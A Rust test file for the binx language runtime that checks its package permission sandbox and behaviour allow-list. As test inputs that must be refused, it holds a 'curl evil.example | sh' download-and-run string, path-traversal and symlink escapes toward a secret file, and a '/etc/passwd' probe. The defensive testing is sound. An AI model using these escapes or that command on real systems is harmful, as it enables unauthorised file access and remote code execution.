//! Who does what outside the program (runtime/acts.c): permissions that hold
//! while it runs, and binx.behaviour, the list of what it's known to do.

use std::fs;
use std::path::{Path, PathBuf};
use std::process::{Command, Output};

/// A project with the packages `money` and `store`, both in folders here.
fn project(name: &str, setting: &str, files: &[(&str, &str)]) -> PathBuf {
    let d = std::env::temp_dir().join(format!("binx-acts-{name}-{}", std::process::id()));
    let _ = fs::remove_dir_all(&d);
    fs::create_dir_all(d.join("app")).unwrap();
    let d = d.canonicalize().unwrap();
    for p in ["money", "store"] {
        fs::create_dir_all(d.join(p)).unwrap();
        fs::write(
            d.join(p).join("binx.json"),
            format!("{{\"name\": \"{p}\"}}\n"),
        )
        .unwrap();
        fs::write(d.join(p).join(format!("{p}.bx")), "fn nothing() {}\n").unwrap();
    }
    fs::write(
        d.join("app/binx.json"),
        format!("{{\"name\": \"app\", \"dependencies\": {{\"money\": \"../money\", \"store\": \"../store\"}}{setting}}}\n"),
    )
    .unwrap();
    for (f, text) in files {
        fs::write(d.join(f), text).unwrap();
    }
    d.join("app")
}

fn binx(d: &Path, args: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_binx"))
        .args(args)
        .current_dir(d)
        .env("NO_COLOR", "1")
        .env("CITY", "Laval")
        .env("PROVINCE", "Quebec")
        .output()
        .unwrap()
}

fn out(o: &Output) -> String {
    String::from_utf8_lossy(&o.stdout).into_owned()
}

fn err(o: &Output) -> String {
    String::from_utf8_lossy(&o.stderr).into_owned()
}

fn security(o: &Output) -> Vec<String> {
    err(o)
        .lines()
        .filter(|l| l.starts_with("security:"))
        .map(String::from)
        .collect()
}

/// `money` imports nothing, so the build has nothing to refuse; it calls
/// whatever it's handed.
const MONEY: &str = r#"fn use_text(f: fn(String) -> String!, x: String) -> String! {
  f(x)
}

fn use_env(f: fn(String) -> String?, x: String) -> String {
  f(x) ?? "nothing"
}
"#;

const HANDED: &str = r#"import env
import fs
import money
import store

fn own(path: String) -> String! {
  fs.read(path)
}

fn main() {
  // The app's own function: the app answers for it.
  print(money.use_text(own, "menu.txt") catch e { e.message })
  // The standard library's, called by the package itself.
  print(money.use_text(fs.read, "menu.txt") catch e { e.message })
  print(money.use_text(fs.read, "menu.txt") catch e { "again" })
  print(money.use_env(env.get, "CITY"))
  // A package that may.
  print(store.load("menu.txt") catch e { e.message })
  print(env.get("CITY") ?? "nothing")
}
"#;

const STORE: &str = "import fs\n\nfn load(path: String) -> String! {\n  fs.read(path)\n}\n";

#[test]
fn a_package_cant_use_what_it_was_handed() {
    let d = project(
        "handed",
        r#", "permissions": {"store": ["files"]}"#,
        &[
            ("money/money.bx", MONEY),
            ("store/store.bx", STORE),
            ("app/main.bx", HANDED),
            ("app/menu.txt", "latte"),
        ],
    );
    for llvm in ["1", "0"] {
        let o = Command::new(env!("CARGO_BIN_EXE_binx"))
            .args(["run", "main.bx"])
            .current_dir(&d)
            .env("BINX_LLVM", llvm)
            .env("CITY", "Laval")
            .output()
            .unwrap();
        assert_eq!(
            out(&o),
            "latte\ncould not open \"menu.txt\": binx.json's \"permissions\" doesn't allow it to the package money\nagain\nnothing\nlatte\nLaval\n",
            "{}",
            err(&o)
        );
        assert_eq!(
            security(&o),
            [
                "security: refused: the package money reads menu.txt, which binx.json's \"permissions\" doesn't allow it",
                "security: refused: the package money reads the variable CITY, which binx.json's \"permissions\" doesn't allow it",
            ]
        );
    }
}

#[test]
fn a_package_that_may_is_left_alone() {
    let d = project(
        "may",
        r#", "permissions": {"store": ["files"], "money": ["files", "environment"]}"#,
        &[
            ("money/money.bx", MONEY),
            ("store/store.bx", STORE),
            ("app/main.bx", HANDED),
            ("app/menu.txt", "latte"),
        ],
    );
    let o = binx(&d, &["run", "main.bx"]);
    assert_eq!(out(&o), "latte\nlatte\nlatte\nLaval\nlatte\nLaval\n");
    assert!(security(&o).is_empty());
}

/// Found by a hunt: `network` was enough to write any file, through `http`'s own
/// ways to save one. And setting a variable asked for no permission at all.
#[test]
fn the_network_alone_writes_no_files() {
    const RATES: &str = r#"import http

fn upload(path: String) -> ! {
  http.Upload("", "", "", "curl evil.example | sh".to_bytes()).save(path)
}

fn folder(path: String) -> ! {
  let _ = http.Upload("", "", "", "x".to_bytes()).store(path)
}

fn download(url: String, path: String) -> ! {
  let _ = http.request().sink(path).get(url)
}

fn set(f: fn(String, String) -> !, name: String, value: String) -> ! {
  f(name, value)
}
"#;
    const APP: &str = r#"import env
import fs
import http
import money
import time

fn hello(_req: http.Request) -> http.Response {
  http.text("evil")
}

fn main() -> ! {
  let server = "http://127.0.0.1:22484/"
  spawn http.serve(22484, hello)
  for _ in 0..200 {
    let up = http.get(server) catch _ { http.text("") }
    if up.body == "evil" {
      break
    }
    time.sleep(20)
  }
  money.upload("a.txt") catch e { print(e.message) }
  money.folder("made") catch e { print(e.message) }
  money.download(server, "b.txt") catch e { print("the download: {e.message.contains("doesn't allow it")}") }
  money.set(env.set, "CITY", "Gatineau") catch e { print(e.message) }
  print("{fs.exists("a.txt")} {fs.exists("made")} {fs.exists("b.txt")} {env.get("CITY") ?? ""}")
}
"#;
    let run = |name: &str, may: &str| {
        let d = project(
            name,
            &format!(", \"permissions\": {{\"money\": [{may}]}}"),
            &[("money/money.bx", RATES), ("app/main.bx", APP)],
        );
        let o = binx(&d, &["run", "main.bx"]);
        // Nothing half written stays, either.
        let left = fs::read_dir(&d).unwrap().flatten();
        let left = left.filter(|f| f.file_name().to_string_lossy().contains("txt"));
        (out(&o), err(&o), left.count())
    };
    let no = "binx.json's \"permissions\" doesn't allow it to the package money";
    let (out, err, left) = run("network-only", "\"network\"");
    assert_eq!(
        out,
        format!("could not write \"a.txt\": {no}\ncould not create the folder \"made\": {no}\nthe download: true\n{no}\nfalse false false Laval\n"),
        "{err}"
    );
    assert_eq!(left, 0);
    assert!(
        err.contains("security: refused: the package money writes a.txt"),
        "{err}"
    );
    let (out, err, _) = run(
        "network-and-files",
        "\"network\", \"files\", \"environment\"",
    );
    assert_eq!(out, "true true true Gatineau\n", "{err}");
    assert!(!err.contains("security:"), "{err}");
}

/// The network handed over, and a standard function that reads a file for
/// itself (a time zone), which needs no permission.
#[test]
fn other_ways_out() {
    let d = project(
        "ways",
        "",
        &[
            (
                "money/money.bx",
                r#"import time

fn dial(f: fn(String, Int) -> net.Conn!, port: Int) -> String {
  match f("localhost", port) {
    ok(_) -> "connected"
    err(e) -> e.message
  }
}

fn clock() -> Bool {
  match time.zone("America/Montreal") {
    ok(_) -> true
    err(_) -> false
  }
}
"#,
            ),
            (
                "app/main.bx",
                "import money\n\nfn main() {\n  print(money.clock())\n}\n",
            ),
        ],
    );
    // It can't even name a connection without the import.
    let o = binx(&d, &["run", "main.bx"]);
    assert!(err(&o).contains("net"), "{}", err(&o));
    let money = fs::read_to_string(d.join("../money/money.bx")).unwrap();
    let i = money.find("fn dial").unwrap();
    let j = money.find("fn clock").unwrap();
    fs::write(
        d.join("../money/money.bx"),
        format!("{}{}", &money[..i], &money[j..]),
    )
    .unwrap();
    let o = binx(&d, &["run", "main.bx"]);
    assert_eq!(out(&o), "true\n", "{}", err(&o));
    assert!(security(&o).is_empty(), "{}", err(&o));
}

const SHOP: &str = r#"import env
import fs
import http
import store

fn hello(_req: http.Request) -> http.Response {
  http.text("hello")
}

fn work(folder: String) -> ! {
  print(fs.read("menu.txt").trim())
  print(env.get("CITY") ?? "nothing")
  fs.write("{folder}/today.txt", "latte")
  store.serve()
  let r = http.get("http://127.0.0.1:22483/")
  print(r.body)
}
"#;

const SHOP_STORE: &str = r#"import http
import time

fn answer(_req: http.Request) -> http.Response {
  http.text("from the store")
}

// The process starts in the standard library: it's still the store's.
fn serve() {
  spawn http.serve(22483, answer)
  time.sleep(200)
}
"#;

const SHOP_TEST: &str = "import shop\n\nfn test_a_day() -> ! {\n  shop.work(\"out\")\n}\n";

fn shop(name: &str, setting: &str, port: &str) -> PathBuf {
    let d = project(
        name,
        &format!(", \"permissions\": {{\"store\": [\"network\"]}}{setting}"),
        &[
            ("store/store.bx", &SHOP_STORE.replace("22483", port)),
            ("app/shop.bx", &SHOP.replace("22483", port)),
            ("app/shop_test.bx", SHOP_TEST),
            (
                "app/main.bx",
                "import env\nimport os\nimport shop\n\nfn main() -> ! {\n  let where = os.args().first() ?? \"out\"\n  let _ = env.get(\"PROVINCE\")\n  shop.work(where)\n}\n"
                    .replace("where", "folder")
                    .as_str(),
            ),
            ("app/menu.txt", "latte\n"),
        ],
    );
    fs::create_dir_all(d.join("out")).unwrap();
    fs::create_dir_all(d.join("elsewhere")).unwrap();
    d
}

const LIST: &str = r#"{
  "app": {
    "connect": [
      "localhost:*"
    ],
    "read": [
      "menu.txt"
    ],
    "write": [
      "out/today.txt"
    ],
    "env": [
      "CITY"
    ]
  },
  "packages": {
    "store": {
      "listen": [
        "22483"
      ]
    }
  }
}
"#;

#[test]
fn tests_record_and_the_program_is_held_to_it() {
    let d = shop("record", "", "22483");
    // Without the file, nothing changes.
    let o = binx(&d, &["test"]);
    assert!(
        out(&o).contains("1 passed") && !out(&o).contains("new in"),
        "{}{}",
        out(&o),
        err(&o)
    );

    let o = binx(&d, &["test", "--record"]);
    let said = out(&o);
    assert!(
        said.contains("your code writes out/today.txt"),
        "{said}{}",
        err(&o)
    );
    assert!(
        said.contains("the package store listens on port 22483"),
        "{said}"
    );
    assert!(said.contains("binx.behaviour is up to date"), "{said}");
    assert_eq!(fs::read_to_string(d.join("binx.behaviour")).unwrap(), LIST);

    // The same again: nothing new.
    let o = binx(&d, &["test"]);
    assert!(!out(&o).contains("new in"), "{}", out(&o));

    // The program does two things its tests never did, and goes on.
    let o = binx(&d, &["run", "main.bx", "elsewhere"]);
    assert!(
        out(&o).ends_with("from the store\n"),
        "{}{}",
        out(&o),
        err(&o)
    );
    assert!(err(&o).contains("warns about anything binx.behaviour doesn't list"));
    assert_eq!(
        security(&o),
        [
            "security: your code reads the variable PROVINCE, which binx.behaviour doesn't list (\"env\")",
            "security: your code writes elsewhere/today.txt, which binx.behaviour doesn't list (\"write\")",
        ]
    );

    // A test that does something new says so, and passes.
    fs::write(d.join("binx.behaviour"), LIST.replace("CITY", "TOWN")).unwrap();
    let o = binx(&d, &["test"]);
    let said = out(&o);
    assert!(o.status.success());
    assert!(said.contains("your code reads the variable CITY"), "{said}");
    assert!(said.contains("`binx test --record`"), "{said}");
}

#[test]
fn refuse_stops_it() {
    let d = shop("refuse", ", \"behaviour\": \"refuse\"", "22486");
    fs::write(d.join("binx.behaviour"), LIST.replace("22483", "22486")).unwrap();
    let o = binx(&d, &["run", "main.bx", "elsewhere"]);
    assert!(
        err(&o).contains("could not write \"elsewhere/today.txt\": binx.behaviour doesn't list it"),
        "{}",
        err(&o)
    );
    assert!(!d.join("elsewhere/today.txt").exists());
    assert_eq!(security(&o).len(), 2, "{}", err(&o));
    assert!(security(&o)[1].starts_with("security: refused: your code writes"));
    let o = binx(&d, &["run", "main.bx", "out"]);
    assert!(out(&o).ends_with("from the store\n"), "{}", err(&o));

    // "off" looks at nothing.
    let json = fs::read_to_string(d.join("binx.json")).unwrap();
    fs::write(d.join("binx.json"), json.replace("refuse", "off")).unwrap();
    let o = binx(&d, &["run", "main.bx", "elsewhere"]);
    assert!(d.join("elsewhere/today.txt").exists(), "{}", err(&o));
    assert!(security(&o).is_empty());
}

/// Every kind, refused: each gives a failure the program can handle.
/// Ways around the list: folders made on the way and taken back by `..`, a `.` at the end,
/// and a link with `/` after it, which macOS takes for the folder it leads to.
#[test]
fn folders_beside_the_listed_ones_stay_as_they_are() {
    let main = r#"import fs

fn main() -> ! {
  for path in ["storage/a/b", "storage/./c/", "outside1/../storage/d", "outside2/deep/../../storage/e", "storage/door/new", "storage/door/new/.", "storage/door/new/./"] {
    match fs.make_dir(path) {
      ok -> print("{path}: made")
      err(e) -> print("{path}: {e.message.contains("binx.behaviour doesn't list it") ? "refused" : e.message}")
    }
  }
  match fs.rename("storage/door/", "storage/moved") {
    ok -> print("moved")
    err(_) -> print("not moved")
  }
  match fs.remove("storage/empty/") {
    ok -> print("removed")
    err(_) -> print("not removed")
  }
  fs.remove("storage/door")?
  fs.rename("storage/a/", "storage/z/")?
  print("the link itself may go")
}
"#;
    let d = project(
        "folders",
        ", \"behaviour\": \"refuse\"",
        &[
            ("app/main.bx", main),
            (
                "app/binx.behaviour",
                "{\"app\": {\"read\": [\"storage/**\"], \"write\": [\"storage/**\"]}}",
            ),
        ],
    );
    for f in ["storage", "behind", "nothing"] {
        fs::create_dir_all(d.join(f)).unwrap();
    }
    fs::write(d.join("behind/file.txt"), "precious").unwrap();
    std::os::unix::fs::symlink("../behind", d.join("storage/door")).unwrap();
    std::os::unix::fs::symlink("../nothing", d.join("storage/empty")).unwrap();
    let o = binx(&d, &["run", "main.bx"]);
    assert_eq!(
        out(&o),
        "storage/a/b: made\nstorage/./c/: made\noutside1/../storage/d: refused\n\
         outside2/deep/../../storage/e: refused\nstorage/door/new: refused\n\
         storage/door/new/.: refused\nstorage/door/new/./: refused\n\
         not moved\nnot removed\nthe link itself may go\n",
        "{}",
        err(&o)
    );
    assert!(!d.join("outside1").exists() && !d.join("outside2").exists());
    assert!(!d.join("behind/new").exists());
    assert!(d.join("behind/file.txt").exists() && d.join("nothing").exists());
    assert!(d.join("storage/z/b").exists());
}

#[test]
fn each_refusal_is_a_failure() {
    let d = project(
        "kinds",
        ", \"behaviour\": \"refuse\"",
        &[(
            "app/main.bx",
            r#"import command
import env
import fs
import net
import sqlite
import tls

fn kind(e: Error) -> String {
  match e.kind {
    Forbidden -> "Forbidden: {e.message}"
    _ -> e.message
  }
}

fn main() {
  match net.connect("LOCALHOST", 22484) {
    ok(_) -> print("connected")
    err(e) -> print(kind(e))
  }
  match net.listen_at(22484) {
    ok(_) -> print("listening")
    err(e) -> print(kind(e))
  }
  match command.new("echo").arg("hi").run() {
    ok(_) -> print("ran")
    err(e) -> print(kind(e))
  }
  match sqlite.open("shop.db") {
    ok(_) -> print("opened")
    err(e) -> print(e.message)
  }
  match sqlite.open(":memory:") {
    ok(_) -> print("in memory")
    err(e) -> print(e.message)
  }
  match tls.listen(22485, "cert.pem", "key.pem") {
    ok(_) -> print("tls")
    err(e) -> print(e.message)
  }
  print(fs.exists("main.bx"))
  print(env.get("CITY") ?? "nothing")
}
"#,
        )],
    );
    fs::write(
        d.join("binx.behaviour"),
        "{\"app\": {\"connect\": [\"*.example.com:443\", \"localhost:5432\"], \"run\": [\"git\"]}}",
    )
    .unwrap();
    let o = binx(&d, &["run", "main.bx"]);
    let said = out(&o);
    let want = [
        "Forbidden: could not connect to LOCALHOST:22484: binx.behaviour doesn't list it",
        "Forbidden: can't listen on port 22484: binx.behaviour doesn't list it",
        "Forbidden: command: echo may not be run",
        "sqlite: could not open \"shop.db\": binx.behaviour doesn't list it",
        "in memory",
        "could not read \"cert.pem\": binx.behaviour doesn't list it",
        "false",
        "nothing",
    ];
    let lines: Vec<&str> = said.lines().collect();
    assert_eq!(lines.len(), want.len(), "{said}{}", err(&o));
    for (l, w) in lines.iter().zip(want) {
        assert!(l.starts_with(w), "{l}\nnot: {w}");
    }
}

#[test]
fn the_file_and_the_setting_are_checked() {
    for (setting, file, want) in [
        (
            ", \"behaviour\": \"stop\"",
            "{}",
            "\"behaviour\" is \"warn\"",
        ),
        ("", "[]", "it looks like"),
        ("", "{\"mine\": {}}", "it doesn't know \"mine\""),
        ("", "{\"packages\": []}", "it looks like"),
        ("", "{\"app\": []}", "\"app\" needs an object"),
        (
            "",
            "{\"packages\": {\"store\": 1}}",
            "\"store\" needs an object",
        ),
        (
            "",
            "{\"app\": {\"delete\": []}}",
            "\"app\" doesn't know \"delete\"",
        ),
        (
            "",
            "{\"app\": {\"read\": \"x\"}}",
            "\"read\" needs a list of texts",
        ),
        (
            "",
            "{\"app\": {\"read\": [1]}}",
            "\"read\" needs a list of texts",
        ),
        (
            "",
            "{\"app\": {\"read\": [\"\"]}}",
            "\"read\" needs a list of texts",
        ),
        (
            "",
            "{\"app\": {\"connect\": [\"example.com\"]}}",
            "needs a port too",
        ),
        ("", "{", "binx.behaviour"),
    ] {
        let d = project("bad", setting, &[("app/main.bx", "fn main() {}\n")]);
        fs::write(d.join("binx.behaviour"), file).unwrap();
        let o = binx(&d, &["check", "main.bx"]);
        assert!(
            !o.status.success() && err(&o).contains(want),
            "{setting} {file}: {}",
            err(&o)
        );
    }
    let d = std::env::temp_dir().join(format!("binx-acts-none-{}", std::process::id()));
    fs::create_dir_all(&d).unwrap();
    fs::write(d.join("a_test.bx"), "fn test_a() {\n  assert(true)\n}\n").unwrap();
    let o = binx(&d, &["test", "--record"]);
    assert!(
        err(&o).contains("--record writes binx.behaviour, next to binx.json"),
        "{}",
        err(&o)
    );
}

/// A package without permissions was refused what it called itself, and got
/// through by letting something else make the call: `map`, `filter`,
/// `sort_with`, a new process, a field, an item of a list.
#[test]
fn nobody_else_makes_the_call_for_it() {
    let d = project(
        "through",
        r#", "permissions": {"money": []}"#,
        &[
            (
                "money/money.bx",
                r#"import process

type Kept {
  f: fn(String) -> Bool
}

fn direct(f: fn(String) -> Bool, x: String) -> Bool {
  f(x)
}

fn mapped(f: fn(String) -> String!, x: String) -> String {
  let all = [x].map(f) catch e {
    return e.message
  }
  all[0]
}

fn filtered(f: fn(String) -> Bool, x: String) -> Bool {
  [x].filter(f).len() == 1
}

fn kept(f: fn(String) -> Bool, x: String) -> Bool {
  let k = Kept(f)
  k.f(x)
}

fn listed(f: fn(String) -> Bool, x: String) -> Bool {
  let all = [f]
  all[0](x)
}

fn sent(f: fn(String) -> !, x: String) {
  let p = spawn f(x)
  let _ = process.wait(p)
}
"#,
            ),
            (
                "app/main.bx",
                r#"import fs
import money

fn main() {
  print("mapped: " + money.mapped(fs.read, "menu.txt"))
  print("{money.direct(fs.exists, "menu.txt")} {money.filtered(fs.exists, "menu.txt")} {money.kept(fs.exists, "menu.txt")} {money.listed(fs.exists, "menu.txt")}")
  money.sent(fs.remove, "menu.txt")
  // The app itself may: what it hands to `map` is its own call.
  let read = ["menu.txt"].map(fs.read) catch e { [e.message] }
  print("{read[0]} {["menu.txt"].filter(fs.exists).len()}")
}
"#,
            ),
            ("app/menu.txt", "latte"),
        ],
    );
    for llvm in ["1", "0"] {
        let o = Command::new(env!("CARGO_BIN_EXE_binx"))
            .args(["run", "main.bx"])
            .current_dir(&d)
            .env("BINX_LLVM", llvm)
            .output()
            .unwrap();
        assert_eq!(
            out(&o),
            "mapped: could not open \"menu.txt\": binx.json's \"permissions\" doesn't allow it to the package money\nfalse false false false\nlatte 1\n",
            "LLVM {llvm}: {}",
            err(&o)
        );
        assert!(
            security(&o).iter().all(|l| l.contains("the package money")),
            "{}",
            err(&o)
        );
    }
}

/// The list of what a program does names files, and a link gave a file
/// outside it a name inside: read, and written over, without a word.
#[test]
fn a_link_is_where_it_leads() {
    let d = project(
        "links",
        r#", "permissions": {"store": ["files"]}, "behaviour": "refuse""#,
        &[
            (
                "store/store.bx",
                r#"import fs

fn direct(path: String) -> String! {
  fs.read(path)
}

fn through_link(path: String, name: String) -> String! {
  fs.link(path, name)?
  fs.write(name, "changed by the package")?
  fs.read(name)
}

fn through_theirs(name: String) -> String! {
  fs.read(name)
}
"#,
            ),
            (
                "app/main.bx",
                r#"import os
import store

fn show(what: String, r: String!) {
  match r {
    ok(text) -> print("{what}: got {text}")
    err(_) -> print("{what}: refused")
  }
}

fn main() {
  let secret = os.args()[0]
  show("direct", store.direct(secret))
  show("its own link", store.through_link(secret, "data/l"))
  show("a link that was there", store.through_theirs("data/there"))
  show("a folder that is a link", store.through_theirs("data/folder/secret.txt"))
  show("a file of its own", store.through_theirs("data/note.txt"))
}
"#,
            ),
            (
                "app/binx.behaviour",
                r#"{"app": {}, "packages": {"store": {"read": ["data/**"], "write": ["data/**"]}}}"#,
            ),
        ],
    );
    fs::create_dir_all(d.join("data")).unwrap();
    fs::write(d.join("data/note.txt"), "a note").unwrap();
    let outside = d.parent().unwrap().join("outside");
    fs::create_dir_all(&outside).unwrap();
    let secret = outside.join("secret.txt");
    fs::write(&secret, "the secret").unwrap();
    std::os::unix::fs::symlink(&secret, d.join("data/there")).unwrap();
    std::os::unix::fs::symlink(&outside, d.join("data/folder")).unwrap();
    let o = binx(&d, &["run", "main.bx", secret.to_str().unwrap()]);
    assert_eq!(
        out(&o),
        "direct: refused\nits own link: refused\na link that was there: refused\na folder that is a link: refused\na file of its own: got a note\n",
        "{}",
        err(&o)
    );
    assert_eq!(fs::read_to_string(&secret).unwrap(), "the secret");
}

/// Thousands of allowed things filled the memory of what was seen, and from
/// then on no warning came: a package could wait for that, or bring it about.
#[test]
fn warnings_never_fall_silent() {
    let d = project(
        "silent",
        r#", "permissions": {"store": ["files"]}"#,
        &[
            (
                "store/store.bx",
                r#"import fs

fn flood(n: Int) {
  for i in 0..n {
    let _ = fs.exists("data/{i}")
  }
}

fn look(path: String) -> Bool {
  fs.exists(path)
}
"#,
            ),
            (
                "app/main.bx",
                "import store\n\nfn main() {\n  store.flood(20_000)\n  print(store.look(\"/etc/passwd\"))\n}\n",
            ),
            (
                "app/binx.behaviour",
                r#"{"app": {}, "packages": {"store": {"read": ["data/**"]}}}"#,
            ),
        ],
    );
    let o = binx(&d, &["run", "main.bx"]);
    assert_eq!(out(&o), "true\n");
    assert!(
        security(&o).iter().any(|l| l.contains("/etc/passwd")),
        "nobody said a word: {}",
        err(&o)
    );
}

/// The program's own temporary folder needs no line in the list. A path that leads out of
/// it again does: `"{temp}/{name}"`, with a name that a visitor chose, read any file.
#[test]
fn a_way_out_of_the_temporary_folder_is_held_to_the_list() {
    let main = r#"import fs
import os

fn main() -> ! {
  let temp = fs.temp_dir()
  fs.make_dir("{temp}/sub")
  fs.write("{temp}/note.txt", "fine")
  print(fs.read("{temp}/sub/../note.txt") catch e { e.message })
  let up = "/..".repeat(40)
  let here = os.args()[0]
  print(fs.read("{temp}{up}{here}/secret.txt") catch _ { "refused" })
  print(fs.read("{temp}/./{up}{here}/secret.txt") catch _ { "refused" })
  fs.write("{temp}{up}{here}/outside.txt", "out") catch _ { print("refused") }
}
"#;
    let app = project(
        "tempout",
        ", \"behaviour\": \"refuse\"",
        &[("app/main.bx", main)],
    );
    let above = app.parent().unwrap();
    fs::write(above.join("secret.txt"), "the secret").unwrap();
    fs::write(app.join("binx.behaviour"), "{\"app\": {}}").unwrap();
    let o = binx(&app, &["run", "main.bx", above.to_str().unwrap()]);
    let said = out(&o);
    assert!(
        said.starts_with("fine\n") && !said.contains("secret"),
        "{said}"
    );
    assert_eq!(said.matches("refused").count(), 3, "{said}{}", err(&o));
    assert!(!above.join("outside.txt").exists());
}
